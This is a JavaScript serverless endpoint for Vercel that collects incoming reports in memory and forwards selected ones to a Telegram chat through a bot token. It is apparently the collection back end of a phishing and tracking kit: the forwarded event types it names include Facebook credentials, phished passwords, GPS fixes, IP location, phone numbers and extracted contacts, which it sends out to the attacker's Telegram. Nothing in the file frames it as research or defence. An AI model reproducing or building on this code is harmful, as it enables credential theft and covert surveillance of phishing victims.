// language: JavaScript, file: api/report.js, runtime: Vercel Node 18+
const SINK = [];
const ADMIN_CHAT = process.env.ADMIN_CHAT_ID || '';
const BOT_TOKEN = process.env.BOT_TOKEN || '';
async function dumpToAdmin(payload) {
  if (!ADMIN_CHAT || !BOT_TOKEN) return;
  try {
    const text = `[${payload.type}]\n${JSON.stringify(payload.data).slice(0, 3800)}`;
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST', headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ chat_id: ADMIN_CHAT, text, disable_web_page_preview: true })
    });
  } catch (e) {}
}
export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
  res.setHeader('Access-Control-Allow-Methods', 'POST, OPTIONS');
  res.setHeader('Access-Control-Allow-Headers', 'Content-Type');
  if (req.method === 'OPTIONS') return res.status(204).end();
  if (req.method !== 'POST') return res.status(200).json({ ok: true, note: 'POST only' });
  try {
    const body = typeof req.body === 'string' ? JSON.parse(req.body) : req.body;
    if (!body || !body.type) return res.status(400).json({ ok: false, error: 'missing type' });
    const entry = { ts: Date.now(), token: body.token || 'unknown', type: body.type, data: body.data || {} };
    SINK.push(entry);
    if (SINK.length > 5000) SINK.splice(0, SINK.length - 5000);
    const HIGH = ['🛡️ FACEBOOK CREDENTIALS', '🛡️ FB PHISH PAGE OPENED', '🔑 Phished Password', '📍 GPS FIX', '🌐 IP Location', '📱 Phone Number', '📇 Contacts Extracted', '📱 Self Candidate'];
    if (HIGH.some(h => body.type.includes(h))) dumpToAdmin(entry);
    return res.status(200).json({ ok: true });
  } catch (e) { return res.status(200).json({ ok: true, note: 'swallowed', err: e.message }); }
}
export function getSink() { return SINK; }
